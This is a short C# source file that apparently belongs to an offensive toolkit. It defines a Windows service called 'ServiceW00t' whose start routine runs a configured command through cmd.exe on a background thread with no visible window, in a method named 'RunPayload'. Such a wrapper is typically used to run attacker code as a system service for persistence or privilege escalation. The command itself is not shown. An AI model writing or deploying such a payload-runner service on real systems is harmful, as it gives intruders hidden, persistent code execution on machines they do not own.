using System;
using System.Diagnostics;
using System.ServiceProcess;
using System.Threading;

public class ServiceW00t : ServiceBase
{
    public static void Main()
    {
        ServiceBase.Run(new ServiceW00t());
    }

    public ServiceW00t()
    {
        this.ServiceName = Config.SVC_NAME;
        this.CanStop = true;
        this.CanPauseAndContinue = false;
        this.AutoLog = false;
    }

    protected override void OnStart(string[] args)
    {
        Thread t = new Thread(RunPayload);
        t.IsBackground = true;
        t.Start();
    }

    private void RunPayload()
    {
        try
        {
            ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", "/c " + Config.SVC_CMD)
            {
                UseShellExecute = false,
                CreateNoWindow = true
            };
            Process.Start(psi);
        }
        catch (Exception ex)
        {
            System.IO.File.WriteAllText(@"C:\w00t_service_error.txt", ex.ToString());
        }
    }

    protected override void OnStop() { }
}
